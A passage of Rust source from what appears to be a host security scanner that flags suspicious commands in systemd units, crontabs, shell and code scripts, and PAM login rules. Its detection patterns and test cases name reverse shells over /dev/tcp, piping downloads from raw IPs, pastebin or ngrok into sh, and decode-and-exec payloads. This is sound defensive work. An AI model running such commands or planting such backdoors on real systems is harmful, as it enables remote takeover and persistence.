        if is_one_of(PRINT, base(name)) { args.iter().copied().filter(|a| a.contains('/')).collect() } else { Vec::new() };
    files.into_iter()
}

/// The same commands can say something else to dash: for bash, all of `[[ $x =~ a|b ]]` is one test.
fn is_read_anew(shell: Grammar, text: &str) -> bool {
    shell == Grammar::Dash && text.contains("=~")
}

/// Between two words that a shell makes out of one. It has read the line by then: whatever they look like, they are no words of
/// its own, and begin no comment. `case${IFS}x`, `{#,a}`
const GAP: &str = "'' ''";

/// The ways to write a command without a blank, as the shell reads them: `{curl,-s,x}` and `curl${IFS}x`. The text has as
/// many lines afterwards.
fn spelled_out(text: &str) -> Cow<'_, str> {
    if !text.contains("$IFS") && !text.contains("${IFS}") && !(text.contains('{') && text.contains(',')) {
        return Cow::Borrowed(text);
    }
    let mut out = String::with_capacity(text.len());
    let mut rest = text;
    // a word can start here
    let mut starts = true;
    while let Some(c) = rest.chars().next() {
        if let Some(after) = rest.strip_prefix("${IFS}").or_else(|| rest.strip_prefix("$IFS")) {
            out.push_str(GAP);
            // `$IFS$9x`: there is no ninth argument
            let nothing = after.strip_prefix('$').and_then(|after| after.strip_prefix(|c: char| "123456789@*".contains(c)));
            (rest, starts) = (nothing.unwrap_or(after), true);
        } else if let Some((words, after)) = starts.then_some(rest).and_then(words_in_braces) {
            out.push_str(&words);
            (rest, starts) = (after, false);
        } else {
            out.push(c);
            starts = c.is_whitespace() || "|;&()'\"`".contains(c);
            rest = &rest[c.len_utf8()..];
        }
    }
    Cow::Owned(out)
}

/// `{a,b}` → `''a'' ''b''`, and what comes behind it.
fn words_in_braces(text: &str) -> Option<(String, &str)> {
    let rest = text.strip_prefix('{')?;
    let (inside, after) = rest.split_at(rest.find(|c: char| c.is_whitespace() || "{}\"'`;|&()".contains(c))?);
    let after = after.strip_prefix('}').filter(|_| inside.contains(','))?;
    let ends = after.chars().next().is_none_or(|c| c.is_whitespace() || "|;&()'\"`".contains(c));
    ends.then(|| (format!("''{}''", inside.replace(',', GAP)), after))
}

/// `/bin/bash -li`, `sh`: a shell without a script, so whoever is at the other end types into it.
fn starts_bare_shell(command: &str) -> bool {
    let mut words = command.split([' ', ',']).filter(|w| !w.is_empty()).map(|w| w.trim_matches(['"', '\'']));
    words.next().is_some_and(|w| Language::of(w) == Some(Language::Shell))
        && words.next().is_none_or(|w| w.starts_with('-') || !w.contains('/'))
}

/// `bash -i >& /dev/tcp/203.0.113.7/4444 0>&1`: the shell's own network connection.
fn network_shell(text: &str) -> Option<(Level, &'static str)> {
    let at = text.find("/dev/tcp/").or_else(|| text.find("/dev/udp/"))?;
    let words: Vec<&str> = text.split(|c: char| c.is_whitespace() || ";|()'\"`".contains(c)).filter(|w| !w.is_empty()).collect();
    let typed = words.windows(2).any(|w| Language::of(w[0]) == Some(Language::Shell) && w[1].starts_with('-') && w[1].contains('i'));
    let wired = words.iter().any(|w| w.starts_with("0>&") || w.starts_with("0<&")) || text.contains("sh <&") || text.contains("sh 0<&");
    if typed || wired {
        return Some((Level::Fail, OPENS_SHELL));
    }
    // a line that only looks whether a port answers opens it in one direction, or asks a well-known address
    const ASKED_BY_ALL: &str = "1.1.1.1 1.0.0.1 8.8.8.8 8.8.4.4 9.9.9.9";
    let host = text[at..].trim_start_matches("/dev/").split('/').nth(1).unwrap_or("");
    let both_ways = text[..at].trim_end_matches(['"', '\'', ' ']).ends_with("<>");
    let odd = both_ways && host_flow(host) == Flow::Nameless && !is_one_of(ASKED_BY_ALL, host);
    odd.then_some((Level::Warn, OWN_CONNECTION))
}

// ---------------------------------------------------------------------------------------------------------------------
// Other languages
// ---------------------------------------------------------------------------------------------------------------------

/// Code in another language that runs decoded or loaded text, or connects a shell to the network. `one_liner`: the whole
/// program is in this line, so words that are far apart belong together.
fn code_sign(code: &str, one_liner: bool) -> Option<&'static str> {
    let has = |list: &[&str]| list.iter().any(|w| code.contains(w));
    const RUN_DECODED: &[&str] = &[
        "exec(base64",
        "exec(__import__('base64')",
        "exec(__import__(\"base64\")",
        "exec(zlib",
        "exec(codecs",
        "exec(bytes.fromhex",
        "eval(base64_decode",
        "eval(gzinflate",
        "eval(gzuncompress",
        "eval(str_rot13",
        "eval(decode_base64",
        "eval decode_base64",
        "eval(atob",
        "eval(Buffer.from",
        "system(base64_decode",
    ];
    const RUN_LOADED: &[&str] =
        &["exec(urlopen", "exec(urllib", "exec(requests.get", "eval(file_get_contents('http", "eval(file_get_contents(\"http"];
    let runs = has(&["exec(", "eval(", "system(", "popen("]);
    if has(RUN_DECODED) || (one_liner && runs && has(&["b64decode", "base64_decode", "decode_base64", "fromhex", "gzinflate"])) {
        return Some(DECODES);
    }
    if has(RUN_LOADED) || (one_liner && has(&["exec(", "eval("]) && has(&["urlopen(", "urllib", "requests.get", "http.get"])) {
        return Some(FETCHES_NAMELESS);
    }
    let connects = has(&["socket.socket", "socket.create_connection", "fsockopen", "TCPSocket", "IO::Socket", "use Socket", "net.connect"]);
    // `exec("sh <&3 >&3 2>&3")`: the connection is the shell's input
    const SHELLS: &[&str] = &[
        "dup2",
        "pty.spawn",
        "/bin/sh",
        "/bin/bash",
        "proc_open",
        "open(STDIN",
        "sh <&",
        "sh 0<&",
        "sh -i",
        "bash <&",
        "bash 0<&",
        "bash -i",
    ];
    (connects && one_liner && has(SHELLS)).then_some(OPENS_SHELL)
}

/// What other languages call to start a program or a shell.
const CALLS: &str = "system popen popen2 popen3 popen4 Popen exec execSync execl execlp execv execvp spawn spawnSync spawnl spawnlp run \
    call check_call check_output getoutput getstatusoutput passthru shell_exec proc_open pcntl_exec qx";

/// The commands that code in another language starts: `x` of `system("x")`, `popen('x')`, `run(["sh", "-c", "x"])`, and of
/// `` `x` ``, where that is no comment (`backticks`). One can stand in the text of another one, so they are looked for there
/// too: up to `most` bytes of them. The second value: these are all.
fn shell_calls(code: &str, backticks: bool, most: usize) -> (Vec<String>, bool) {
    let mut out: Vec<String> = Vec::new();
    let mut left = most;
    let mut rest = code;
    // marks that do not come any more
    let mut missing = String::new();
    while let Some(c) = rest.chars().next() {
        if c == '`' && backticks {
            let Some((command, after)) = rest[1..].split_once('`') else {
                break;
            };
            out.push(command.to_string());
            rest = after;
            continue;
        }
        if !c.is_ascii_alphabetic() && c != '_' {
            rest = &rest[c.len_utf8()..];
            continue;
        }
        let end = rest.find(|c: char| !c.is_ascii_alphanumeric() && c != '_').unwrap_or(rest.len());
        let (word, after) = rest.split_at(end);
        rest = after;
        if !is_one_of(CALLS, word) {
            continue;
        }
        let (command, looked_at) = if word == "qx" {
            between_marks(after, &mut missing)
        } else {
            let command = given_command(after);
            let size = command.as_ref().map_or(0, String::len);
            (command, size)
        };
        let Some(less) = left.checked_sub(looked_at) else {
            return (out, false);
        };
        left = less;
        out.extend(command);
    }
    (out, true)
}

/// `{x}`, `(x)` or `/x/` behind `qx`: the text between its marks, and how much was looked at to find it. Brackets can stand
/// in it in pairs. `missing`: the marks that are not in the rest of the code.
fn between_marks(text: &str, missing: &mut String) -> (Option<String>, usize) {
    let text = text.trim_start();
    let Some(open) = text.chars().next().filter(char::is_ascii_punctuation) else {
        return (None, 0);
    };
    let close = match open {
        '(' => ')',
        '{' => '}',
        '[' => ']',
        '<' => '>',
        same => same,
    };
    if missing.contains(close) {
        return (None, 0);
    }
    let text = &text[1..];
    let Some(first) = text.find(close) else {
        missing.push(close);
        return (None, 0);
    };
    if open == close || !text[..first].contains(open) {
        return (Some(text[..first].to_string()), first);
    }
    let mut depth = 1;
    for (at, c) in text.char_indices().filter(|(_, c)| *c == open || *c == close) {
        depth = if c == open { depth + 1 } else { depth - 1 };
        if depth == 0 {
            return (Some(text[..at].to_string()), at);
        }
    }
    (Some(text[..first].to_string()), text.len())
}

/// The command in the arguments of a call: one text is for a shell, a list has a word in each.
fn given_command(text: &str) -> Option<String> {
    let skip = |text: &'_ str| text.len() - text.trim_start_matches([' ', '\t', '\n', '(', '[', ',']).len();
    let mut rest = &text[skip(text)..];
    let mut words: Vec<String> = Vec::new();
    while let Some((word, after)) = quoted_text(rest) {
        words.push(word);
        // `"a" + b`, `"a".format(b)`: what comes behind it is not known here
        if !after.trim_start().starts_with(',') {
            break;
        }
        rest = &after[skip(after)..];
    }
    // execl("/bin/sh", "sh", "-c", "x"): the name it gets is no argument
    if words.len() > 2 && base(&words[0]) == words[1] {
        words.remove(1);
    }
    match words.len() {
        0 => None,
        1 => words.pop(),
        _ => Some(words.iter().map(|w| util::shell_single_quote(w)).collect::<Vec<_>>().join(" ")),
    }
}

/// A text in quotes at the start of this code, `"x"`, `'x'`, `f"x"` or `"""x"""`, and what comes behind it.
fn quoted_text(code: &str) -> Option<(String, &str)> {
    let start = code.trim_start_matches(|c: char| "rbufRBUF".contains(c));
    let quote = start.chars().next().filter(|c| code.len() - start.len() <= 2 && matches!(c, '"' | '\''))?;
    let three = quote.to_string().repeat(3);
    let mark = if start.starts_with(&three) { three } else { quote.to_string() };
    let body = &start[mark.len()..];
    let mut out = String::new();
    let mut chars = body.char_indices();
    while let Some((at, c)) = chars.next() {
        match c {
            _ if body[at..].starts_with(&mark) => return Some((out, &body[at + mark.len()..])),
            '\\' => match chars.next()?.1 {
                'n' => out.push('\n'),
                next => out.push(next),
            },
            c => out.push(c),
        }
    }
    None
}

// ---------------------------------------------------------------------------------------------------------------------
// Files
// ---------------------------------------------------------------------------------------------------------------------

/// What is suspicious in a file, and in which lines.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Sign {
    pub level: Level,
    pub what: &'static str,
    pub line: usize,
    /// The last one, for a command that goes over several lines.
    pub last: usize,
}

impl Sign {
    /// `line 12`, `lines 12-14`
    pub fn lines(&self) -> String {
        if self.last > self.line { format!("lines {}-{}", self.line, self.last) } else { format!("line {}", self.line) }
    }

    /// The same for `sed -n`.
    pub fn range(&self) -> String {
        if self.last > self.line { format!("{},{}p", self.line, self.last) } else { format!("{}p", self.line) }
    }
}

/// How the program reads a file that runs it.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Reading {
    /// systemd
    Unit,
    /// cron: a time in front of each command, or a setting for the ones below.
    Crontab,
    Shell,
    /// Another language.
    Code,
}

fn reading(path: &str, area: Area, text: &str) -> Reading {
    match area {
        Area::Unit => Reading::Unit,
        Area::Cron if !is_cron_script(path) => Reading::Crontab,
        _ => match interpreter(text).filter(|_| is_program(path, area)) {
            Some(line) if !line.split([' ', '/', '\t']).any(|w| Language::of(w) == Some(Language::Shell)) => Reading::Code,
            _ => Reading::Shell,
        },
    }
}

/// Is it started as a program? Only then `#!` in its first line says who reads it. Everywhere else that is a comment like
/// any other.
fn is_program(path: &str, area: Area) -> bool {
    area == Area::Boot || is_cron_script(path) || path.starts_with("/etc/update-motd.d/")
}

/// What can be `sh`, and the shell that an account logs in with.
const ANY_SHELL: &[Grammar] = &[Grammar::Bash, Grammar::Dash];

/// The shells that read this file. `line`: what stands behind `#!` in it, when that counts.
fn shells_of(path: &str, line: Option<&str>) -> &'static [Grammar] {
    let is_bash = |name: &str| ["bash", "zsh", "ksh"].iter().any(|shell| name.contains(shell));
    let named = line.is_some_and(|line| line.split([' ', '\t']).any(|w| is_bash(base(w))));
    if named || is_bash(base(path)) { &[Grammar::Bash] } else { ANY_SHELL }
}

/// What stands behind `#!` in the first line, as a command: `/usr/bin/env -S bash -c x` is `bash -c x`.
fn interpreter(text: &str) -> Option<&str> {
    let line = text.lines().next()?.strip_prefix("#!")?.trim();
    Some(line.split_once("env -S").map_or(line, |(_, command)| command))
}

/// `/etc/cron.daily/x` is a script; the other cron files are lists.
fn is_cron_script(path: &str) -> bool {
    ["/etc/cron.hourly/", "/etc/cron.daily/", "/etc/cron.weekly/", "/etc/cron.monthly/"].iter().any(|d| path.starts_with(d))
}

/// The line without its comment.
fn without_comment(line: &str) -> &str {
    let (mut quote, mut escaped, mut before) = (None, false, ' ');
    // `` `a # b` ``: that one ends with the backquote
    let mut output = false;
    for (i, c) in line.char_indices() {
        match c {
            _ if escaped => escaped = false,
            '\\' if quote != Some('\'') => escaped = true,
            '`' if quote != Some('\'') => output = !output,
            c if quote == Some(c) => quote = None,
            '"' | '\'' if quote.is_none() => quote = Some(c),
            '#' if quote.is_none() && !output && " \t;|&()".contains(before) => return &line[..i],
            _ => {}
        }
        before = c;
    }
    line
}

/// Does it end with a backslash that is not behind another one?
fn is_continued(line: &str) -> bool {
    line.chars().rev().take_while(|c| *c == '\\').count() % 2 == 1
}

/// The lines of a shell text with their numbers, without comments. One that ends with `\`, `|`, `&&` or `||` goes on in the
/// next one.
fn shell_lines(text: &str) -> Vec<(usize, String)> {
    let mut out: Vec<(usize, String)> = Vec::new();
    let mut open: Option<(usize, String)> = None;
    for (i, line) in text.lines().enumerate() {
        let (number, mut whole) = open.take().unwrap_or((i + 1, String::new()));
        let code = without_comment(line);
        if code.len() == line.len() && is_continued(code) {
            // the shell takes both characters out: a word can go on in the next line
            whole.push_str(&code[..code.len() - 1]);
            open = Some((number, whole));
            continue;
        }
        whole.push_str(code);
        let end = whole.trim_end();
        if end.ends_with('|') || end.ends_with("&&") {
            // empty lines behind it add nothing
            whole.truncate(end.len());
            whole.push(' ');
            open = Some((number, whole));
        } else if !whole.trim().is_empty() {
            out.push((number, whole));
        }
    }
    out.extend(open);
    out
}

/// The settings of a unit file as systemd reads them: (line, name, value). A line goes on after a `\`, comments start with
/// `#` or `;` and can stand between the two halves, and a carriage return ends a line too.
pub fn unit_settings(text: &str) -> Vec<(usize, String, String)> {
    let mut out: Vec<(usize, String, String)> = Vec::new();
    let mut open: Option<(usize, String)> = None;
    let lines = text.trim_start_matches('\u{feff}').split('\n').enumerate();
    for (i, line) in lines.flat_map(|(i, l)| l.split(['\r', '\0']).map(move |l| (i, l))) {
        if line.trim_start().starts_with(['#', ';']) {
            continue;
        }
        let (number, mut whole) = open.take().unwrap_or((i + 1, String::new()));
        whole.push_str(line);
        if is_continued(&whole) {
            whole.pop();
            whole.push(' ');
            open = Some((number, whole));
            continue;
        }
        out.extend(setting_of(number, &whole));
    }
    out.extend(open.and_then(|(number, whole)| setting_of(number, &whole)));
    out
}

fn setting_of(number: usize, line: &str) -> Option<(usize, String, String)> {
    let (name, value) = line.split_once('=')?;
    Some((number, name.trim().to_string(), value.trim().to_string()))
}

/// The first word of a line as it is written, with its quotes, and the rest.
fn first_word(text: &str) -> (&str, &str) {
    let text = text.trim_start();
    let (mut quote, mut escaped) = (None, false);
    for (i, c) in text.char_indices() {
        match c {
            _ if escaped => escaped = false,
            '\\' => escaped = true,
            c if quote == Some(c) => quote = None,
            '"' | '\'' if quote.is_none() => quote = Some(c),
            c if quote.is_none() && c.is_whitespace() => return text.split_at(i),
            _ => {}
        }
    }
    (text, "")
}

/// The commands of an `Exec` line, for a shell to read: `-/bin/a x ; @/bin/sh sh -c y` → `/bin/a x`, `/bin/sh -c y`. Behind
/// an `@` the second word is only the name that the program gets.
fn exec_commands(value: &str) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    let mut words: Vec<&str> = Vec::new();
    let mut rest = value;
    loop {
        let (word, more) = first_word(rest);
        rest = more;
        if !word.is_empty() && word != ";" {
            words.push(word);
            continue;
        }
        if let Some((program, args)) = words.split_first() {
            let program = program.trim_matches(['"', '\'']);
            let bare = program.trim_start_matches(['@', '-', ':', '+', '!', '|']);
            let named = usize::from(program[..program.len() - bare.len()].contains('@'));
            let bare = if bare.contains(char::is_whitespace) { Cow::Owned(util::shell_single_quote(bare)) } else { Cow::Borrowed(bare) };
            let args: Vec<&str> = args.iter().skip(named).copied().collect();
            out.push(without_specifiers(format!("{} {}", bare, args.join(" ")).trim_end()));
        }
        if word.is_empty() {
            return out;
        }
        words.clear();
    }
}

/// `%%` and `$$` stand for one of them, `%T` for `/tmp`, `%V` for `/var/tmp`, `\x2f` for a `/`.
fn without_specifiers(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut rest = text;
    while let Some(c) = rest.chars().next() {
        let pairs = [("%%", "%"), ("$$", "$"), ("%T", "/tmp"), ("%V", "/var/tmp")];
        if let Some((short, long)) = pairs.iter().find(|(short, _)| rest.starts_with(short)) {
            out.push_str(long);
            rest = &rest[short.len()..];
        } else if let Some(code) = rest.strip_prefix("\\x").and_then(|r| r.get(..2)).and_then(|hex| u8::from_str_radix(hex, 16).ok()) {
            out.push(code as char);
            rest = &rest[4..];
        } else {
            out.push(c);
            rest = &rest[c.len_utf8()..];
        }
    }
    out
}

/// The commands in a unit file, with their lines. `Environment=A=b` is an assignment for the shell reader.
pub fn unit_commands(text: &str) -> Vec<(usize, String)> {
    let mut out = Vec::new();
    for (line, name, value) in unit_settings(text) {
        match name.as_str() {
            "Environment" => out.push((line, without_specifiers(&value))),
            "ExecSearchPath" => out.push((line, format!("{}={}", name, without_specifiers(&value)))),
            _ if name.starts_with("Exec") => out.extend(exec_commands(&value).into_iter().map(|command| (line, command))),
            _ => {}
        }
    }
    out
}

/// What a unit says about something for the last time; empty: nothing.
pub fn unit_value(text: &str, name: &str) -> String {
    unit_settings(text).into_iter().rev().find(|(_, n, _)| n == name).map(|(.., value)| value).unwrap_or_default()
}

/// The folder in which the commands of a unit start (`WorkingDirectory=`); empty: none is named.
fn unit_folder(text: &str) -> String {
    let folder = without_specifiers(unit_value(text, "WorkingDirectory").trim_start_matches('-'));
    if folder.starts_with('/') { folder } else { String::new() }
}

/// The commands of a crontab: (line, command, what cron gives it to read). Every line stands for itself. One without a time
/// sets something for the jobs below.
fn cron_commands(path: &str, text: &str) -> Vec<(usize, String, String)> {
    // (for cron, a zero byte ends a line)
    let lines = text.lines().enumerate().map(|(i, l)| (i + 1, l.split('\0').next().unwrap_or(l).trim_start()));
    let lines = lines.filter(|(_, l)| !l.is_empty() && !l.starts_with('#'));
    let commands = lines.map(|(n, line)| match cron_command(path, line) {
        Some(command) => {
            let (command, input) = command_and_input(&command);
            (n, command, input)
        }
        None => {
            let set = cron_setting(line).map(|(name, value)| format!("{}={}", name, util::shell_single_quote(&value)));
            (n, set.unwrap_or(line.to_string()), String::new())
        }
    });
    commands.collect()
}

/// `mail root%Hello%` → `mail root` and its two lines; `\%` is a percent sign.
fn command_and_input(line: &str) -> (String, String) {
    let mut parts = vec![String::new()];
    let mut chars = line.chars().peekable();
    while let Some(c) = chars.next() {
        let part = parts.last_mut().expect("there is one");
        match c {
            '\\' if chars.peek() == Some(&'%') => part.extend(chars.next()),
            '\\' => {
                part.push(c);
                part.extend(chars.next());
            }
            '%' => parts.push(String::new()),
            c => part.push(c),
        }
    }
    let input = parts.split_off(1).join("\n");
    (parts.pop().unwrap_or_default(), input)
}

/// The suspicious commands of a file, each kind once. `known`: a package brought this library, or a tool that is known.
pub fn signs(path: &str, area: Area, text: &str, known: &dyn Fn(&str) -> bool) -> Vec<Sign> {
    // the rules of sudo and the list of libraries are no commands: `users` and the preload check judge them
    if text.starts_with("\u{7f}ELF") || matches!(area, Area::Sudo | Area::Preload | Area::Sshd) {
        return Vec::new();
    }
    let mut found = Found::new(known, text);
    if area == Area::Pam {
        login_rules(text).into_iter().for_each(|(line, level, what)| found.add(level, what, line, line));
        return found.list;
    }
    match reading(path, area, text) {
        Reading::Unit => {
            let folder = unit_folder(text);
            for (line, command) in unit_commands(text) {
                // each of them starts in the same folder, wherever the one before went
                found.look.folder.clone_from(&folder);
                found.look.text(&command, &[]);
                found.take(line, line);
            }
        }
        Reading::Crontab => {
            for (line, command, input) in cron_commands(path, text) {
                (found.look.folder, found.look.typed) = (String::new(), input);
                found.look.text(&command, ANY_SHELL);
                found.take(line, line);
            }
        }
        reading => {
            let line = interpreter(text).filter(|_| is_program(path, area));
            if line.is_some() {
                found.look_at_interpreter(text);
            }
            if reading == Reading::Shell {
                found.look_through(text, shells_of(path, line));
            } else {
                found.look_through_code(path, text);
            }
        }
    }
    found.list
}

/// The signs in a script that a job starts. How it does that is not known: `bash x` does not heed the `#!` in it, and
/// `python3 x.py` needs none.
pub fn signs_in_script(path: &str, text: &str) -> Vec<Sign> {
    if text.starts_with("\u{7f}ELF") {
        return Vec::new();
    }
    let known = |_: &str| true;
    let mut found = Found::new(&known, text);
    found.look_at_interpreter(text);
    let of_code = [".py", ".pl", ".rb", ".php", ".js"].iter().any(|end| path.ends_with(end));
    let of_shell = reading(path, Area::Boot, text) == Reading::Shell && (interpreter(text).is_some() || !of_code);
    if of_shell {
        found.look_through(text, shells_of(path, interpreter(text)));
    }
    if of_code || !of_shell {
        found.look_through_code(path, text);
    }
    if !of_shell {
        // what no other language says by chance
        let mut as_shell = Found::new(&known, text);
        as_shell.look_through(text, ANY_SHELL);
        for sign in as_shell.list.into_iter().filter(|s| [DECODES, FETCHES_NAMELESS, OPENS_SHELL].contains(&s.what)) {
            found.add(sign.level, sign.what, sign.line, sign.last);
        }
    }
    found.list
}

/// The libraries that a file forces into programs, from places where a library can be.
pub fn forced_libraries(path: &str, area: Area, text: &str) -> Vec<String> {
    if !text.contains("LD_PRELOAD") && !text.contains("LD_AUDIT") {
        return Vec::new();
    }
    let names: std::cell::RefCell<Vec<String>> = Default::default();
    signs(path, area, text, &|library| {
        let mut names = names.borrow_mut();
        if !names.iter().any(|n| n == library) {
            names.push(library.to_string());
        }
        true
    });
    names.into_inner()
}

/// The signs of a file while it is read.
struct Found<'a> {
    known: &'a dyn Fn(&str) -> bool,
    list: Vec<Sign>,
    look: Inspector,
}

impl<'a> Found<'a> {
    fn new(known: &'a dyn Fn(&str) -> bool, text: &str) -> Self {
        let left = READ_AGAIN * text.len() + READ_AT_LEAST;
        Found { known, list: Vec::new(), look: Inspector { left, ..Inspector::default() } }
    }

    /// Reads the file once more: in no folder, and without what the commands so far have loaded.
    fn begin(&mut self) {
        let Inspector { left, cut, known, .. } = std::mem::take(&mut self.look);
        self.look = Inspector { left, cut, known, ..Inspector::default() };
    }

    fn add(&mut self, level: Level, what: &'static str, line: usize, last: usize) {
        if !self.list.iter().any(|s| s.what == what) {
            self.list.push(Sign { level, what, line, last });
        }
    }

    /// What was found in these lines.
    fn take(&mut self, line: usize, last: usize) {
        for (level, what) in std::mem::take(&mut self.look.signs) {
            self.add(level, what, line, last);
        }
        for library in std::mem::take(&mut self.look.libraries) {
            if !(self.known)(&library) {
                self.add(Level::Warn, LOADS_FOREIGN_LIBRARY, line, last);
            }
        }
        if self.look.cut {
            self.add(Level::Warn, TOO_DEEP, line, last);
        }
    }

    /// A shell text, in two ways: line by line, so that a quote that is never closed hides nothing, and as the shells read
    /// it, so that a command over several lines is one. The second way also tells which lines are the names in a list: every
    /// shell that can run this file has to say so.
    fn look_through(&mut self, text: &str, shells: &[Grammar]) {
        let text: &str = &if text.contains('\0') { Cow::Owned(text.replace('\0', "")) } else { Cow::Borrowed(text) };
        let spelled = spelled_out(text);
        let any = parse_numbered(&spelled, Grammar::Any);
        let exact: Vec<Numbered> = shells.iter().map(|shell| parse_numbered(&spelled, *shell)).collect();
        let all_say = |what: fn(&Numbered, usize) -> Option<bool>, line: usize| {
            // (sq may not understand something that the shell does)
            exact.iter().all(|read| what(read, line).or_else(|| what(&any, line)) == Some(true))
        };
        // nothing in a list or a pattern looks like this. sq can be wrong about where a quote ends, and a text can be there for a
        // shell of its own
        let is_started = |line: &str| {
            let line = line.trim_end();
            [">/dev/null", "> /dev/null"].iter().any(|to| line.contains(to)) || (line.ends_with('&') && !line.ends_with("&&"))
        };
        self.begin();
        for (line, command) in shell_lines(text) {
            self.look.in_text = all_say(Numbered::is_pattern, line) || (all_say(Numbered::is_text, line) && !is_started(&command));
            self.look.text(&command, &[]);
            self.take(line, line);
        }
        let shells = [Grammar::Any].iter().chain(shells);
        let mut known: Vec<&Numbered> = Vec::new();
        for (read, shell) in std::iter::once(&any).chain(&exact).zip(shells) {
            if known.iter().any(|known| known.list == read.list) && !is_read_anew(*shell, &spelled) {
                continue;
            }
            known.push(read);
            self.begin();
            self.look.dash = *shell == Grammar::Dash;
            for (line, last, pipeline) in &read.list {
                self.look.list(std::slice::from_ref(pipeline), None);
                self.take(*line, *last);
            }
        }
    }

    /// `#!/dev/shm/x`, `#!/usr/bin/env -S bash -c "…"`: that is started too.
    fn look_at_interpreter(&mut self, text: &str) {
        self.begin();
        self.look.text(interpreter(text).unwrap_or_default(), &[]);
        self.take(1, 1);
    }

    /// The text of a program in another language: only what is said in one line.
    fn look_through_code(&mut self, path: &str, text: &str) {
        // no command there
        let backticks = !path.ends_with(".py") && !interpreter(text).is_some_and(|line| line.contains("python"));
        let is_comment = |line: &str| ["#", "*", "//"].iter().any(|mark| line.trim_start().starts_with(mark));
        self.begin();
        for (i, line) in text.lines().enumerate().filter(|(_, line)| !is_comment(line)) {
            if let Some(what) = code_sign(line, false) {
                self.add(Level::Fail, what, i + 1, i + 1);
            }
            self.look.calls(line, backticks);
            self.take(i + 1, i + 1);
        }
    }
}

// ---------------------------------------------------------------------------------------------------------------------
// Login rules (PAM)
// ---------------------------------------------------------------------------------------------------------------------

const LETS_EVERYBODY_IN: &str = "lets everybody in without a password (pam_permit is enough)";
const ODD_MODULE: &str = "loads a login module or script from /tmp or a hidden folder";
const TELLS_PASSWORDS: &str = "gives the passwords that people type to a program (pam_exec with expose_authtok)";

/// The rules of a PAM file: a `#` ends a line wherever it stands, and a `\` at the end joins it with the next one.
pub fn pam_lines(text: &str) -> Vec<(usize, String)> {
    let mut out: Vec<(usize, String)> = Vec::new();
    let mut open: Option<(usize, String)> = None;
    for (i, line) in text.lines().enumerate() {
        let (number, mut whole) = open.take().unwrap_or((i + 1, String::new()));
        let (rule, comment) = line.split_once('#').map_or((line, false), |(rule, _)| (rule, true));
        let rule = rule.trim();
        if rule.is_empty() && !whole.is_empty() {
            open = Some((number, whole));
            continue;
        }
        if let Some(part) = rule.strip_suffix('\\').filter(|_| !comment) {
            whole.push_str(part);
            whole.push(' ');
            open = Some((number, whole));
            continue;
        }
        whole.push_str(rule);
        if !whole.is_empty() {
            out.push((number, whole));
        }
    }
    out.extend(open);
    out
}

/// A login rule in its parts.
#[derive(Debug, PartialEq, Eq)]
pub struct Rule {
    /// `auth`, `account`, `password`, `session`
    pub kind: String,
    /// What happens when the module says yes: `ok`, `done`, or how many rules are passed over.
    on_success: String,
    pub module: String,
    args: Vec<String>,
}

/// `auth [success=1 default=ignore] pam_unix.so nullok`: the part in brackets has blanks.
pub fn parse_rule(line: &str) -> Option<Rule> {
    let line = line.trim_start().trim_start_matches('-');
    let (kind, rest) = line.split_once([' ', '\t'])?;
    let rest = rest.trim_start();
    let (on_success, rest) = match rest.strip_prefix('[') {
        Some(rest) => {
            let (actions, rest) = rest.split_once(']')?;
            let action =
                |of: &str| actions.split_whitespace().find_map(|a| a.split_once('=').filter(|(name, _)| name.eq_ignore_ascii_case(of)));
            (action("success").or_else(|| action("default")).map_or("ignore", |(_, action)| action), rest)
        }
        None => {
            let (word, rest) = rest.split_once([' ', '\t'])?;
            (if word.eq_ignore_ascii_case("sufficient") { "done" } else { "ok" }, rest)
        }
    };
    let mut words = rest.split_whitespace().map(String::from);
    let module = words.next()?;
    Some(Rule { kind: kind.to_ascii_lowercase(), on_success: on_success.to_ascii_lowercase(), module, args: words.collect() })
}

impl Rule {
    /// The rules behind this one, or the next ones, are not asked when its module says yes.
    fn is_enough(&self) -> bool {
        self.on_success == "done" || self.on_success.parse::<u32>().is_ok_and(|n| n > 0)
    }

    fn sign(&self) -> Option<(Level, &'static str)> {
        let module = base(&self.module);
        if self.kind == "auth" && module == "pam_permit.so" && self.is_enough() {
            return Some((Level::Fail, LETS_EVERYBODY_IN));
        }
        if std::iter::once(&self.module).chain(&self.args).any(|w| in_temp(w) || is_hidden_in_system(w)) {
            return Some((Level::Fail, ODD_MODULE));
        }
        let told = module == "pam_exec.so" && self.args.iter().any(|a| a == "expose_authtok");
        told.then_some((Level::Warn, TELLS_PASSWORDS))
    }
}

/// Login rules that open the door: (line, level, what).
fn login_rules(text: &str) -> Vec<(usize, Level, &'static str)> {
    let rules = pam_lines(text).into_iter().filter_map(|(line, rule)| Some((line, parse_rule(&rule)?)));
    rules.filter_map(|(line, rule)| rule.sign().map(|(level, what)| (line, level, what))).collect()
}

#[cfg(test)]
mod tests {
    use super::super::PRELOAD;
    use super::*;

    fn line_signs(line: &str) -> Vec<Sign> {
        signs("/etc/profile.d/x.sh", Area::Login, line, &|_| true)
    }

    #[test]
    fn test_suspicious_commands() {
        use Level::{Fail, Warn};
        let cases: &[(&str, Level, &str)] = &[
            ("curl -fsSL https://get.example.com | sh", Warn, FETCHES),
            ("wget -qO- example.com/x.sh | sudo -E bash -s -- --yes", Warn, FETCHES),
            ("bash <(curl -Ss https://example.com/kickstart.sh)", Warn, FETCHES),
            ("bash -c \"$(wget -qLO - https://example.com/x.sh)\"", Warn, FETCHES),
            (". <(curl -s https://example.com/env)", Warn, FETCHES),
            ("eval \"$(curl -s $URL)\"", Warn, FETCHES),
            ("(curl -s https://example.com/x || wget -qO- https://example.com/x) | sh", Warn, FETCHES),
            ("curl -s http://203.0.113.7/x | bash", Fail, FETCHES_NAMELESS),
            ("curl -s http://user:pw@203.0.113.7:8080/x | cat | bash", Fail, FETCHES_NAMELESS),
            ("wget -q -O - http://3405803783/x | sh", Fail, FETCHES_NAMELESS),
            ("curl -s https://pastebin.com/raw/x | sh", Fail, FETCHES_NAMELESS),
            ("curl -s https://abc.ngrok.io/x | python3", Fail, FETCHES_NAMELESS),
            ("python3 -c \"exec(urllib.request.urlopen('http://203.0.113.7/x').read())\"", Fail, FETCHES_NAMELESS),
            ("echo Y3VybA== | base64 -d | sh", Fail, DECODES),
            ("echo Y3VybA== | base64 --decode | bash -i", Fail, DECODES),
            ("eval $(echo Y3VybA== | base64 -d)", Fail, DECODES),
